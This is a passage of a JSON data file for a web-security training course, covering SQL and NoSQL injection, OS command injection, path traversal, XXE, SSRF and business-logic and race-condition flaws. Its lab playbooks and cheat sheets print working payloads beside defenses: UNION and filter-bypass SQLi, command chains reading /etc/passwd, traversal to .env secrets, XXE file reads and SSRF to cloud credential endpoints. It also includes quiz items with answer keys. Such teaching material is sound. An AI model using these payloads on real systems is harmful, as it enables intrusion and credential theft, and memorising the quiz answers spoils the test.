`SELECT * FROM users WHERE username = ?`). The database pre-compiles the SQL structure before inserting user input, so `'`, `--`, `UNION`, and `AND` are treated purely as plain text data — never as SQL commands.\n",
        "keyTakeaways": [
          "On SQLite targets, query `sqlite_master WHERE type='table'` to discover hidden tables.",
          "Bypass single-pass filters using trailing `-- --`, `/**/` instead of spaces, and nested `SELSELECTECT` / `UNIUNIONON` keywords.",
          "Parameterized queries (Prepared Statements) using `?` placeholders completely prevent SQL injection."
        ]
      }
    ],
    "quiz": [
      {
        "id": "q-ch9-1",
        "question": "What is the single most effective defense against all forms of SQL Injection?",
        "options": [
          "Replacing all single quotes with double quotes.",
          "Using parameterized queries (Prepared Statements) with bound parameters.",
          "Installing a Web Application Firewall (WAF).",
          "Filtering the word 'SELECT' from all input."
        ],
        "correctIndex": 1,
        "explanation": "Parameterized queries separate SQL code from data. The database treats parameters strictly as literal values, never executing them as SQL commands regardless of what characters they contain.",
        "difficulty": "Easy"
      },
      {
        "id": "q-ch9-2",
        "question": "When executing a UNION-based SQL injection, what two conditions must the attacker's injected SELECT statement satisfy?",
        "options": [
          "It must be run by the database 'sa' or 'root' superuser.",
          "It must return the exact same number of columns as the original query, and the data types of corresponding columns must be compatible.",
          "It must execute within less than 50 milliseconds.",
          "It must only query the sqlite_master table."
        ],
        "correctIndex": 1,
        "explanation": "Standard SQL requires that all queries combined via the UNION operator return identical column counts and have compatible data types in each respective column position.",
        "difficulty": "Medium"
      },
      {
        "id": "q-ch9-3",
        "question": "In a MongoDB / Express environment, what query payload bypasses authentication when input is parsed directly as JSON?",
        "options": [
          "`' OR 1=1--`",
          "`{\"username\": {\"$ne\": null}, \"password\": {\"$ne\": null}}`",
          "`<script>alert(1)</script>`",
          "`../../../../etc/passwd`"
        ],
        "correctIndex": 1,
        "explanation": "Using the MongoDB `$ne` (not equal) or `$gt` operator causes the query to match any document where username and password are not null, effectively logging in as the first user in the database.",
        "difficulty": "Hard"
      },
      {
        "id": "q-ch9-code-1",
        "question": "Code review (Python): `cur.execute(f\"SELECT * FROM users WHERE name = '{u}'\")`. Which fix completely eliminates SQL injection?",
        "options": [
          "Replace single quotes with `u.replace(\"'\", \"\")`",
          "Block uppercase `SELECT` and `UNION` with regex",
          "Use parameterized queries: `cur.execute('SELECT * FROM users WHERE name = ?', (u,))`",
          "Base64-encode `u` before inserting it into the f-string"
        ],
        "correctIndex": 2,
        "explanation": "String stripping and regex blacklists are routinely bypassed (e.g., hex literals, nested keywords). Parameterized queries strictly separate SQL syntax from user data.",
        "difficulty": "Easy"
      },
      {
        "id": "q-ch9-code-2",
        "question": "When exploiting UNION-based SQLi and the query returns 3 columns where only column 2 is rendered as text on the page, which payload safely extracts usernames?",
        "options": [
          "`' UNION SELECT username FROM users--`",
          "`' UNION SELECT NULL, username, NULL FROM users--`",
          "`' UNION ALL DROP TABLE users--`",
          "`' ORDER BY username--`"
        ],
        "correctIndex": 1,
        "explanation": "UNION requires matching the exact column count (3). NULL is compatible with any column type, so placing `username` in the rendered string slot (column 2) extracts the data cleanly.",
        "difficulty": "Medium"
      }
    ],
    "level": "Intermediate",
    "topics": [
      {
        "title": "Injecting into Interpreted Contexts",
        "subtopics": [
          "Bypassing a Login"
        ]
      },
      {
        "title": "Injecting into SQL",
        "subtopics": [
          "Exploiting a Basic Vulnerability",
          "Injecting into Different Statement Types",
          "Finding SQL Injection Bugs",
          "Fingerprinting the Database",
          "The UNION Operator",
          "Extracting Useful Data",
          "Extracting Data with UNION",
          "Bypassing Filters",
          "Second-Order SQL Injection",
          "Advanced Exploitation",
          "Beyond SQL Injection: Escalating the Database Attack",
          "Using SQL Exploitation Tools",
          "SQL Syntax and Error Reference",
          "Preventing SQL Injection"
        ]
      },
      {
        "title": "Injecting into NoSQL",
        "subtopics": [
          "Injecting into MongoDB"
        ]
      },
      {
        "title": "Injecting into XPath",
        "subtopics": [
          "Subverting Application Logic",
          "Informed XPath Injection",
          "Blind XPath Injection",
          "Finding XPath Injection Flaws",
          "Preventing XPath Injection"
        ]
      },
      {
        "title": "Injecting into LDAP",
        "subtopics": [
          "Exploiting LDAP Injection",
          "Finding LDAP Injection Flaws",
          "Preventing LDAP Injection"
        ]
      },
      {
        "title": "Summary & Review",
        "subtopics": [
          "Summary",
          "Questions"
        ]
      }
    ],
    "labLink": {
      "lab": "sqli",
      "label": "Launch Live SQLi Lab"
    },
    "cheatSheet": [
      {
        "title": "Auth Bypass Probe",
        "probe": "' OR '1'='1",
        "payload": "admin' -- ",
        "defense": "Parameterized queries / prepared statements everywhere."
      },
      {
        "title": "UNION Column Count",
        "probe": "' ORDER BY 3--",
        "payload": "' UNION SELECT NULL, username, password FROM users--",
        "defense": "Separate SQL structure from data literals; least-privilege DB user."
      },
      {
        "title": "Blind Boolean",
        "probe": "' AND 1=1-- vs ' AND 1=2--",
        "payload": "admin' AND SUBSTR(password,1,1)='a'--",
        "defense": "Eliminate concatenation; monitor anomalous query patterns."
      },
      {
        "title": "SQLite & Hard Bypass",
        "probe": "sqlite_master / no-space WAF",
        "payload": "'/**/UNIUNIONON/**/SELSELECTECT/**/name,sql,type/**/FROM/**/sqlite_master--",
        "defense": "Use Parameterized Queries (Prepared Statements with ? placeholders)."
      }
    ]
  },
  {
    "id": "ch10",
    "number": 10,
    "title": "Chapter 10: Attacking Back-End Components",
    "subtitle": "OS Command Injection, Path Traversal, XXE & SSRF",
    "icon": "terminal",
    "category": "Server-Side Injections",
    "readingTime": "35 min",
    "overview": "Master high-impact attacks against server-side infrastructure: OS Command Injection, Path Traversal / File Inclusion (LFI/RFI), XML External Entity (XXE) injection, Server-Side Request Forgery (SSRF), and SMTP injection.",
    "sections": [
      {
        "id": "ch10-command-injection",
        "title": "OS Command Injection & Dynamic Execution",
        "content": "\n### OS Command Injection\n\nOccurs when an application passes unsanitized user data directly to a system shell (`sh`, `bash`, `cmd.exe`) via functions like `system()`, `exec()`, `popen()`, or backticks.\n\n```php\n// Vulnerable PHP Code\n$ip = $_POST['ip'];\n$output = shell_exec(\"ping -c 3 \" . $ip);\necho \"<pre>$output</pre>\";\n```\n\n#### Command Separators & Bypasses\n* **Shell Delimiters**: `;`, `&`, `&&`, `|`, `||`, newline (`%0a`), backticks (`` `cmd` ``), `$()`\n* **Payload**: `8.8.8.8; id; cat /etc/passwd` or `8.8.8.8 | whoami`\n* **Space Filtering Bypasses**:\n  * `${IFS}` (Linux internal field separator): `cat${IFS}/etc/passwd`\n  * Brace expansion: `{cat,/etc/passwd}`\n  * Input redirection: `cat</etc/passwd`\n* **Keyword Filtering Bypasses**:\n  * Concatenation: `c'a't /etc/pass'w'd`\n  * Environment variables: `$u=cat; $u /etc/passwd`\n  * Base64 decoding: `echo d2hvYW1p | base64 -d | sh`\n",
        "keyTakeaways": [
          "Avoid calling OS shell interpreters directly.",
          "If system execution is unavoidable, use native APIs that pass arguments as an explicit array without invoking a shell."
        ]
      },
      {
        "id": "ch10-path-traversal",
        "title": "Path Traversal & File Inclusion (LFI / RFI)",
        "content": "\n### Path Traversal (Directory Traversal)\n\nOccurs when user input is used to construct a file path without sufficient path normalization or sandboxing:\n\n```http\nGET /loadImage?filename=../../../../etc/passwd HTTP/1.1\nHost: target.example.com\n```\n\n#### Traversal Evasion Techniques\n* **Nested Traversal Sequences**: If the app strips `../` once non-recursively:\n  * Input: `....//....//....//etc/passwd` -> When `../` is removed, leaves `../../etc/passwd`!\n* **URL Encoding**: `%2e%2e%2f` (`../`), double encoding `%252e%252e%252f`.\n* **Null Byte Injection (Legacy PHP < 5.3.4)**: `../../../../etc/passwd%00.png` truncates the trailing extension in C-based runtimes.\n\n### Server-Side Request Forgery (SSRF)\nWhen a backend server fetches a remote URL provided by the user (e.g., 'Import avatar from URL'):\n* **Attack**: Point the server at internal, unauthenticated microservices or cloud metadata endpoints:\n  * AWS / GCP Cloud Metadata: `http://169.254.169.254/latest/meta-data/iam/security-credentials/`\n  * Internal Loopback: `http://127.0.0.1:8080/admin`\n",
        "keyTakeaways": [
          "Validate file paths against an explicit whitelist of allowed filenames.",
          "Use path canonicalization (`realpath()`) and verify that the target starts with the intended base directory.",
          "Filter SSRF using strict URL whitelists and disable internal IP ranges (127.0.0.1, 10.0.0.0/8, 169.254.169.254)."
        ]
      },
      {
        "id": "ch10-xxe",
        "title": "XML External Entity (XXE) Injection",
        "content": "\n### Exploiting XML Interpreters\n\nXML documents can define custom entities. If the XML parser has external entity resolution enabled, an attacker can read arbitrary local files or trigger SSRF:\n\n```xml\n<?xml version=\"1.0\" encoding=\"ISO-8859-1\"?>\n<!DOCTYPE foo [\n  <!ELEMENT foo ANY >\n  <!ENTITY xxe SYSTEM \"file:///etc/passwd\" >]>\n<stockCheck>\n  <productId>&xxe;</productId>\n</stockCheck>\n```\n* **Impact**: Local File Read (LFI), SSRF against internal services, Denial of Service (Billion Laughs entity expansion attack).\n* **Prevention**: Explicitly disable Document Type Definition (DTD) processing and external entity resolution in the parser configuration:\n```python\n# Secure Python defusedxml\nfrom defusedxml.ElementTree import parse\n```\n",
        "keyTakeaways": [
          "Disable external DTD parsing (`disallow-doctype-decl`) in all XML parsers.",
          "Prefer modern data formats like JSON over XML where possible."
        ]
      },
      {
        "id": "ch10-interview-deep-dive",
        "title": "Interview Deep-Dives, Bypasses & Q&A",
        "content": "### Interview Deep-Dives & Real-World Bypasses\n\n\n#### Injecting OS Commands\n\nCommand injection occurs when untrusted input is passed to a system shell interpreter (sh, bash, cmd.exe) via functions like system(), exec(), or backticks.\n\n```\n# VULNERABLE CODE (PHP):\n$ip = $_GET['ip'];\nsystem(\"ping -c 2 \" . $ip); // Payload: 127.0.0.1; cat /etc/passwd\n\n# SHELL DELIMITERS:\n;  &  &&  |  ||  `cmd`  $(cmd)  \\n (%0a)\n\n# WHITE-SPACE BYPASSES:\ncat${IFS}/etc/passwd\n{cat,/etc/passwd}\ncat</etc/passwd\n\n# SECURE CODE (Pass arguments as array to execve directly without a shell):\nimport subprocess\nsubprocess.run([\"ping\", \"-c\", \"2\", user_ip], shell=False, check=True)\n```\n\n> **Q: How does setting shell=False in Python subprocess prevent command injection? \u2014 A: It bypasses the shell interpreter entirely and invokes the OS execve() syscall with an argument vector. Shell delimiters (; | &) are treated as literal arguments rather than command separators.**\n\n#### Path Traversal Vulnerabilities\n\nPath traversal (directory traversal) allows an attacker to navigate outside the intended document root and read arbitrary files using traversal sequences (`../`).\n\n```\n# TRAVERSAL SEQUENCES & ENCODINGS:\n../../../../etc/passwd\n..%2f..%2f..%2fetc%2fpasswd (URL encoded)\n%252e%252e%252f (Double URL encoded)\n....//....//etc/passwd (Nested sequence bypasses single replace)\n\n# VULNERABLE PREFIX CHECK (Missing trailing slash!):\nFile baseDir = new File(\"/var/www/uploads\").getCanonicalFile();\nFile target = new File(baseDir, userInput).getCanonicalFile();\n\nif (!target.getPath().startsWith(baseDir.getPath())) {\n    throw new SecurityException(\"Directory traversal attempt detected!\");\n}\n// BUG: '/var/www/uploads_private/flag.txt'.startsWith('/var/www/uploads') is TRUE!\n\n# SECURE CANONICALIZATION (Must include trailing separator!):\nString safePrefix = baseDir.getPath() + File.separator;\nif (!target.getPath().startsWith(safePrefix)) {\n    throw new SecurityException(\"Directory traversal attempt detected!\");\n}\n```\n\n> **Q: How do you securely validate a user-supplied file path against path traversal? \u2014 A: Resolve the canonical path using the filesystem API (realpath or getCanonicalFile), then verify that the target canonical path strictly begins with the expected root base directory string.**\n\n#### Injecting XML External Entities\n\nXML External Entity (XXE) vulnerabilities occur when XML parsers resolve external entity declarations (SYSTEM entities) defined in untrusted user-supplied XML documents.\n\n```\n<!-- Classic File Exfiltration XXE Payload -->\n<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n<!DOCTYPE data [\n  <!ENTITY file SYSTEM \"file:///etc/passwd\">\n]>\n<userInfo>\n  <name>&file;</name>\n</userInfo>\n\n<!-- SECURE CONFIGURATION (Python defusedxml) -->\nimport defusedxml.ElementTree as ET\ntree = ET.parse(xml_file) # Automatically disables DTDs and entity expansion\n\n<!-- SECURE CONFIGURATION (Java DocumentBuilderFactory) -->\ndbf.setFeature(\"http://apache.org/xml/features/disallow-doctype-decl\", true);\ndbf.setFeature(\"http://xml.org/sax/features/external-general-entities\", false);\ndbf.setFeature(\"http://xml.org/sax/features/external-parameter-entities\", false);\n```\n\n> **Q: What is the most robust remediation for XML External Entity (XXE) injection? \u2014 A: Disable DTD (Document Type Definition) processing entirely (`disallow-doctype-decl: true`). If DTDs are required, disable external general entities and parameter entities.**",
        "keyTakeaways": [
          "Avoid invoking shell interpreters. Pass arguments as discrete arrays directly to the operating system process API.",
          "Always canonicalize file paths before evaluating whether the target path resides within the intended directory boundary.",
          "Disable external entity resolution and DOCTYPE declarations in all XML parsers."
        ]
      },
      {
        "id": "ch10-lab-playbook",
        "title": "Step-by-Step Path Traversal Playbook: .env Secrets & Trailing-Slash Bugs",
        "content": "\n### Practical File Read & Boundary Bypass Guide\n\nWhen an endpoint loads files relative to an upload directory (e.g., `/var/www/html/uploads/`), attackers test three progressively harder techniques:\n\n#### 1. Easy Level: OS Files & Application `.env` Secrets\n* **Stepping to OS Root (`/etc/passwd`)**: Count directory depth from `/var/www/html/uploads/` (4 folders deep) and climb up with `../../../../etc/passwd`.\n* **Hunting Application Config Secrets (`../config/.env`)**: Real breaches rarely stop at `/etc/passwd`! Web apps frequently store database passwords (`DB_PASS`) and signing keys (`JWT_SECRET`) inside a sibling `config/.env` file one level up (`/var/www/html/config/.env`). Only **one** `../` is needed from `/var/www/html/uploads/`: `../config/.env`.\n\n#### 2. Medium Level: Bypassing Single-Pass `../` Stripping\n* If the backend does `filename = filename.replace(\"../\", \"\")` once:\n  * Inject nested dots & slashes: `....//....//....//....//etc/passwd`.\n  * When the server strips the inner `../`, the remaining characters stitch back together into `../../../../etc/passwd`!\n\n#### 3. Hard Level: The Missing Trailing Slash (`/`) Prefix Bug\n* Many developers fix traversal by calling `realpath()`, then checking:\n  ```python\n  if not canonical_path.startswith('/var/www/html/uploads'):\n      block()\n  ```\n* **Spot the tiny missing character!** Because the forward slash **`/`** at the end of `/var/www/html/uploads/` was forgotten, ANY sibling folder whose name starts with `uploads` passes the security check!\n* **Exploit**: Request `../uploads_private/flag.txt`! It resolves to `/var/www/html/uploads_private/flag.txt`, which starts with `/var/www/html/uploads` and leaks sensitive private files.\n\n#### 4. Patched Level: Trailing Slash Enforcement\n* Appending the trailing slash (`/var/www/html/uploads/`) or using Python `os.path.commonpath([base_dir, target]) == base_dir` guarantees `/var/www/html/uploads_private` is rejected cleanly.\n",
        "keyTakeaways": [
          "Always test `../config/.env` alongside `/etc/passwd` to uncover `DB_PASS` and `JWT_SECRET` secrets.",
          "Bypass single-strip filters with `....//....//` and exploit prefix checks missing a trailing `/` via sibling folders like `../uploads_private/`."
        ]
      },
      {
        "id": "ch10-cmdi-xxe-playbook",
        "title": "Step-by-Step CMDi & XXE Lab Playbook: Delimiters, %0a & Renamed Entities",
        "content": "\n### Mastering OS Command Injection & XXE Step by Step\n\n#### 1. OS Command Injection (Lab 10: Ping Diagnostic Utility)\n* **Easy**: The server appends your input straight to a ping command. Chain a second command using `;` or `|` → `8.8.8.8; cat flag.txt` or `8.8.8.8; id`.\n* **Medium (`;` and Spaces Blocked)**: Switch to a pipe `|` and replace spaces with the Linux shell variable **`${IFS}`** (Internal Field Separator): `8.8.8.8|cat${IFS}flag.txt`.\n* **Hard (Operators `; | & $ ( )` & Spaces Blocked)**: Command shells also treat **newlines (`\\n` / URL-encoded `%0a`)** as a command separator! Send `8.8.8.8%0aid` to execute `id` on a fresh line.\n* **Patched**: Validate hostnames strictly with an allowlist regex AND invoke `subprocess.run([\"ping\", host], shell=False)` — setting `shell=False` skips the shell interpreter completely!\n\n#### 2. XML External Entity / XXE Injection (Lab 11)\n* **Easy**: Declare a custom XML entity pointing to a local file URI inside `<!DOCTYPE>`:\n  ```xml\n  <!DOCTYPE data [<!ENTITY xxe SYSTEM \"file:///etc/xxe_secret.txt\">]><user>&xxe;</user>\n  ```\n* **Medium (`ENTITY xxe` Blocked)**: Weak WAF rules look only for the literal name `xxe`. Simply rename your entity (for example `<!ENTITY sec SYSTEM \"file:///etc/xxe_secret.txt\">` with `&sec;`)!\n* **Patched**: Use **`defusedxml`** in Python (or disable `disallow-doctype-decl` in Java/C#), which rejects `<!DOCTYPE>` declarations before parsing!\n",
        "keyTakeaways": [
          "Bypass filtered command separators/spaces with `|`, `${IFS}`, and newline `%0a`; defend with `subprocess(..., shell=False)`.",
          "If `ENTITY xxe` is blocked by a naive WAF, rename the XML entity (`sec`); prevent XXE cleanly using `defusedxml`."
        ]
      }
    ],
    "quiz": [
      {
        "id": "q-ch10-1",
        "question": "Which cloud metadata endpoint is commonly targeted via SSRF on AWS EC2 instances to retrieve temporary IAM credentials?",
        "options": [
          "`http://localhost:3306`",
          "`http://169.254.169.254/latest/meta-data/`",
          "`http://aws.amazon.com/credentials`",
          "`http://192.168.1.1/admin`"
        ],
        "correctIndex": 1,
        "explanation": "The link-local IPv4 address 169.254.169.254 is used by AWS (and other cloud providers) to provide instance metadata, including temporary IAM role security credentials.",
        "difficulty": "Easy"
      },
      {
        "id": "q-ch10-2",
        "question": "In a Linux OS command injection scenario where whitespace is blocked, which token can replace spaces?",
        "options": [
          "`%20%20`",
          "`${IFS}`",
          "`<space>`",
          "`\\x00`"
        ],
        "correctIndex": 1,
        "explanation": "${IFS} represents the shell's Internal Field Separator (defaulting to space, tab, and newline) and is widely used to separate command arguments when spaces are stripped.",
        "difficulty": "Medium"
      },
      {
        "id": "q-ch10-3",
        "question": "What is the primary root cause of XML External Entity (XXE) vulnerabilities?",
        "options": [
          "The XML document is missing an SSL certificate.",
          "The XML parser is configured to resolve external entity declarations (SYSTEM entities) defined in the document's DTD.",
          "The server uses Linux instead of Windows.",
          "The client submits XML instead of HTML."
        ],
        "correctIndex": 1,
        "explanation": "XXE occurs because legacy XML parsers by default parse and expand external SYSTEM entities declared in the DTD, allowing attackers to access local file paths and internal network URLs.",
        "difficulty": "Medium"
      },
      {
        "id": "q-ch10-code-1",
        "question": "Code review: `if not os.path.realpath(target).startswith('/var/www/uploads'): abort(403)`. What subtle bypass exists?",
        "options": [
          "There is no bypass; realpath always prevents traversal",
          "Missing trailing slash allows sibling directory bypass such as `/var/www/uploads_private/secret.txt`",
          "It fails on HTTP/2 requests",
          "It blocks legitimate PNG uploads"
        ],
        "correctIndex": 1,
        "explanation": "Always compare against `base_dir + os.sep` (i.e. `/var/www/uploads/`) or use `os.path.commonpath([base_dir, target]) == base_dir` so sibling directories cannot match the prefix.",
        "difficulty": "Hard"
      },
      {
        "id": "q-ch10-code-2",
        "question": "An SSRF endpoint lets users supply a profile image URL to fetch on the server. Which internal target is most dangerous on AWS/GCP cloud VMs?",
        "options": [
          "`https://example.com/favicon.ico`",
          "`http://169.254.169.254/latest/meta-data/iam/security-credentials/`",
          "`https://8.8.8.8/`",
          "`mailto:admin@example.com`"
        ],
        "correctIndex": 1,
        "explanation": "The link-local metadata endpoint `169.254.169.254` can leak temporary cloud IAM credentials when IMDSv1 is enabled. Mitigate with IMDSv2 + strict host allowlists.",
        "difficulty": "Medium"
      }
    ],
    "level": "Intermediate",
    "topics": [
      {
        "title": "Injecting OS Commands",
        "subtopics": [
          "Example 1: Injecting Via Perl",
          "Example 2: Injecting Via ASP",
          "Injecting Through Dynamic Execution",
          "Finding OS Command Injection Flaws",
          "Finding Dynamic Execution Vulnerabilities",
          "Preventing OS Command Injection",
          "Preventing Script Injection Vulnerabilities"
        ]
      },
      {
        "title": "Manipulating File Paths",
        "subtopics": [
          "Path Traversal Vulnerabilities",
          "File Inclusion Vulnerabilities"
        ]
      },
      {
        "title": "Injecting into XML Interpreters",
        "subtopics": [
          "Injecting XML External Entities",
          "Injecting into SOAP Services",
          "Finding and Exploiting SOAP Injection",
          "Preventing SOAP Injection"
        ]
      },
      {
        "title": "Injecting into Back-end HTTP Requests",
        "subtopics": [
          "Server-side HTTP Redirection",
          "HTTP Parameter Injection"
        ]
      },
      {
        "title": "Injecting into Mail Services",
        "subtopics": [
          "E-mail Header Manipulation",
          "SMTP Command Injection",
          "Finding SMTP Injection Flaws",
          "Preventing SMTP Injection"
        ]
      },
      {
        "title": "Summary & Review",
        "subtopics": [
          "Summary",
          "Questions"
        ]
      }
    ],
    "labLink": {
      "lab": "path",
      "label": "Launch Path Traversal Lab"
    },
    "cheatSheet": [
      {
        "title": "Path Traversal",
        "probe": "../../etc/passwd | ../config/.env",
        "payload": "....//....//etc/passwd or ../uploads_private/flag.txt (missing trailing / bug)",
        "defense": "Resolve realpath() and enforce strict base_dir + '/' trailing slash prefix."
      },
      {
        "title": "OS Command Injection",
        "probe": "; id / | whoami",
        "payload": "$(whoami) or `id`",
        "defense": "Never pass user input to shell=True; use argv arrays."
      },
      {
        "title": "SSRF Metadata Probe",
        "probe": "http://127.0.0.1:8080/",
        "payload": "http://169.254.169.254/latest/meta-data/",
        "defense": "Allowlist target hosts, block RFC1918/link-local IPs, enforce IMDSv2."
      },
      {
        "title": "XXE Probe",
        "probe": "<!DOCTYPE foo [<!ENTITY xxe SYSTEM 'file:///etc/passwd'>]>",
        "payload": "<user>&xxe;</user>",
        "defense": "Disable DTDs and external entity resolution in XML parser."
      }
    ]
  },
  {
    "id": "ch11",
    "number": 11,
    "title": "Chapter 11: Attacking Application Logic",
    "subtitle": "Flaws in Business Logic, State Transitions & Race Conditions",
    "icon": "cpu",
    "category": "Application Logic",
    "readingTime": "30 min",
    "overview": "Dive into the most elusive class of web vulnerabilities: business logic flaws. Learn how attackers violate developer assumptions, abuse state machines, manipulate currencies/limits, cheat bulk discounts, and exploit race conditions.",
    "sections": [
      {
        "id": "ch11-logic-flaws",
        "title": "The Nature of Logic Flaws: Violating Assumptions",
        "content": "\n### What Are Business Logic Vulnerabilities?\n\nUnlike SQLi or XSS, business logic flaws do not stem from syntactic parsing errors. The application behaves **exactly as coded**, but the code's design makes flawed assumptions about how users will interact with the system!\n\n> **Automated scanners are largely blind to logic flaws** because scanners cannot understand the intended business context of an application.\n\n#### Classic Real-World Examples\n1. **Proceeding to Checkout (Step Skipping)**:\n   * A 3-step checkout: `/cart` -> `/pay` -> `/confirm_order`.\n   * *Flaw*: An attacker adds an expensive laptop to `/cart`, then skips `/pay` and sends a POST directly to `/confirm_order`. If the server fails to verify payment completion in its session state, the order ships for free!\n2. **Negative Quantities & Values**:\n   * Purchasing item A (Price: $1000, Qty: 1) and item B (Price: $10, Qty: -99).\n   * Total calculated: `1000 + (-990) = $10`! The user buys a $1000 laptop for $10!\n3. **Currency Rounding & Precision Abuse**:\n   * Exploiting fractional cents in transactions (e.g., repeatedly transferring $0.004 which rounds down for the sender but rounds up for the recipient).\n4. **Coupon & Discount Abuse**:\n   * Applying the same single-use discount coupon multiple times concurrently or applying 100% discount codes to ineligible categories.\n",
        "keyTakeaways": [
          "Logic flaws cannot be found by generic signature scanners; they require contextual human analysis.",
          "Always test negative numbers, unexpected parameter combinations, and out-of-order workflow steps."
        ]
      },
      {
        "id": "ch11-races",
        "title": "Race Conditions & State Manipulation",
        "content": "\n### Time-of-Check to Time-of-Use (TOCTOU)\n\nWhen an application checks a condition in one operation and updates state in a subsequent operation, a window of vulnerability opens:\n\n```\nThread 1 (Request A): Check Balance ($100 >= $100) -> OK!\nThread 2 (Request B): Check Balance ($100 >= $100) -> OK! (Checks BEFORE Thread 1 deducts!)\nThread 1: Deduct $100 -> Balance = $0 -> Transfer $100\nThread 2: Deduct $100 -> Balance = -$100 -> Transfer $100! ($200 transferred from $100 balance!)\n```\n\n#### Exploiting Race Conditions in Web Apps\n* **Tools**: Burp Suite Repeater (Send group in parallel / HTTP/2 single-packet attack), Turbo Intruder.\n* **Targets**: Redeeming gift cards, withdrawal requests, voting polls, limited-stock flash sales.\n* **Defense**: Database-level transactions with row-level locks (`SELECT ... FOR UPDATE`), mutexes, or atomic database operations (`UPDATE accounts SET balance = balance - 100 WHERE id = 1 AND balance >= 100`).\n",
        "keyTakeaways": [
          "Use HTTP/2 single-packet attacks to synchronize concurrent requests down to microsecond precision.",
          "Enforce strict atomic database updates and mutexes for financial and state-altering workflows."
        ]
      },
      {
        "id": "ch11-interview-deep-dive",
        "title": "Interview Deep-Dives, Bypasses & Q&A",
        "content": "### Interview Deep-Dives & Real-World Bypasses\n\n\n#### Logic Flaw Fundamentals\n\nBusiness logic flaws stem from broken developer assumptions rather than parsing bugs. Code executes exactly as written, but fails to anticipate adversarial workflows like step-skipping, negative quantities, or race conditions.\n\n```\n# SCENARIO: Multistep Checkout Bypass\nStep 1: POST /cart/add (Item: Rolex, Qty: 1)\nStep 2: POST /checkout/shipping (Address entered)\nStep 3: POST /checkout/payment (SKIPPED BY ATTACKER!)\nStep 4: POST /checkout/order-confirm (Order shipped for free!)\n\n# SCENARIO: Negative Parameter Manipulation\nPOST /cart/add\nitem_id=laptop&price=1200&quantity=1\nPOST /cart/add\nitem_id=sticker&price=5&quantity=-200\nTotal calculated: 1200 + (-1000) = $200!\n\n# DEFENSE:\nEnforce finite state machine checks in server session. Step 4 must verify:\nsession.order_status == PAYMENT_CONFIRMED.\nReject non-positive integers on quantity parameters: assert quantity > 0.\n```\n\n> **Q: Why are business logic vulnerabilities invisible to conventional automated vulnerability scanners? \u2014 A: Automated scanners look for syntax anomalies, error messages, and reflection signatures. Logic flaws produce valid 200 OK responses adhering to HTTP rules; only human threat modeling spots rule violations.**",
        "keyTakeaways": [
          "Verify state machine integrity on the server and enforce bounds checks on all mathematical inputs."
        ]
      },
      {
        "id": "ch11-lab-playbook",
        "title": "Step-by-Step Logic Playbook: Negative Math, Step Skipping & Client-Side Flags",
        "content": "\n### Mastering Business Logic Checkout Bypasses\n\nFollow each defense tier to understand how checkout flaws evolve and how to catch every variant:\n\n#### 1. Baseline & Easy: Negative Quantity Arithmetic\n* Normally, 1 Laptop (`$1,200`) + 2 Stickers (`$10` each) totals `$1,220` computed server-side.\n* **Negative Quantity Bug**: If the backend checks `price` on the server but forgets to validate `qty >= 0`, sending `laptopQty = 1` and `stickerQty = -120` produces `1200 + (-1200) = $0`!\n\n#### 2. Medium: Workflow Step-Skipping (`/checkout/confirm`)\n* On Medium, negative quantities are blocked (`qty < 0` → HTTP 400).\n* However, if you call the final confirmation endpoint (`POST /checkout/confirm`) directly without finishing payment first, and the server does not check a server-side paid order record, checkout succeeds for `$0`!\n\n#### 3. Hard: Client-Controlled JSON State (`\"paymentDone\": true`)\n* **Why It Fails**: Developers sometimes patch direct step-skipping by requiring a JSON field like `\"paymentDone\": true` in the request body instead of reading payment status from the backend database/Stripe webhook!\n* **How to Exploit**: Intercept the request in Burp Suite or edit the cURL JSON body to inject client-controlled state:\n  ```json\n  {\"difficulty\":\"hard\", \"action\":\"confirm\", \"laptopQty\":1, \"stickerQty\":0, \"paymentDone\":true}\n  ```\n* Because the user controls the entire HTTP JSON body, setting `paymentDone: true` cheats the server!\n\n#### 4. Patched: Authoritative Server State Machine\n* A patched checkout endpoint rejects negative/zero quantities (`HTTP 400 Bad Request`) and blocks any unconfirmed `POST /checkout/confirm` call with **`HTTP 403 Forbidden`** unless a real payment gateway callback verified the transaction on the server.\n",
        "keyTakeaways": [
          "Always test negative item quantities, direct calls to final workflow endpoints, and client-controlled boolean flags like `paymentDone: true`.",
          "Payment confirmation must live exclusively in server-side DB state — never inside a JSON body sent by the browser."
        ]
      },
      {
        "id": "ch11-race-playbook",
        "title": "Step-by-Step Race Condition (TOCTOU) Lab Playbook",
        "content": "\n### Practical Multi-Threaded Race Condition Guide (Lab 13)\n\n* **Easy (Missing Lock)**: When `/api/lab/race` checks `if redeemed < 1`, pauses briefly during processing (`time.sleep`), and updates `balance += 50` *without* a mutex lock, firing **5 concurrent parallel requests** causes all 5 threads to pass the initial check before any thread finishes updating `redeemed`!\n* **Patched (Mutex / Atomic Update)**: Wrapping the check-and-increment in a server mutex lock (`threading.Lock()`) or database row lock (`SELECT ... FOR UPDATE`) guarantees **only 1** (`1x`) coupon redemption succeeds, while concurrent duplicates get `HTTP 409 Conflict`.\n",
        "keyTakeaways": [
          "Test state-changing coupons, withdrawals, and votes using parallel request bursts.",
          "Enforce mutex locks or atomic SQL `UPDATE ... WHERE redeemed = 0` checks."
        ]
      }
    ],
    "quiz": [
      {
        "id": "q-ch11-1",
        "question": "Why are automated web vulnerability scanners usually incapable of detecting business logic flaws?",
        "options": [
          "Vulnerability scanners do not understand HTML5 syntax.",
          "Logic flaws adhere to valid syntax and HTTP specifications; only human understanding of the business domain can detect that an operation violates intended business rules.",
          "Automated scanners are blocked by all web servers.",
          "Logic flaws only occur in desktop applications."
        ],
        "correctIndex": 1,
        "explanation": "Because logic flaws do not produce standard error codes or trigger signature matches (like SQL syntax errors or script reflections), scanners see normal 200 OK responses and cannot recognize business rule violations.",
        "difficulty": "Easy"
      },
      {
        "id": "q-ch11-2",
        "question": "An attacker sends two simultaneous requests to redeem a $50 gift card. Both succeed, crediting $100 total. What vulnerability was exploited?",
        "options": [
          "Cross-Site Scripting (XSS)",
          "A Time-of-Check to Time-of-Use (TOCTOU) Race Condition",
          "SQL Injection",
          "Path Traversal"
        ],
        "correctIndex": 1,
        "explanation": "This is a classic race condition where both threads check the card's validity before either thread marks the card as redeemed in the database.",
        "difficulty": "Medium"
      },
      {
        "id": "q-ch11-3",
        "question": "How should an e-commerce platform defend against negative quantity attacks (e.g. submitting `quantity=-5`)?",
        "options": [
          "Disable the checkout page on weekends.",
          "Enforce strict server-side validation ensuring that quantity values are positive integers strictly greater than zero.",
          "Use HTTPS encryption.",
          "Encode the quantity parameter using HTML entities."
        ],
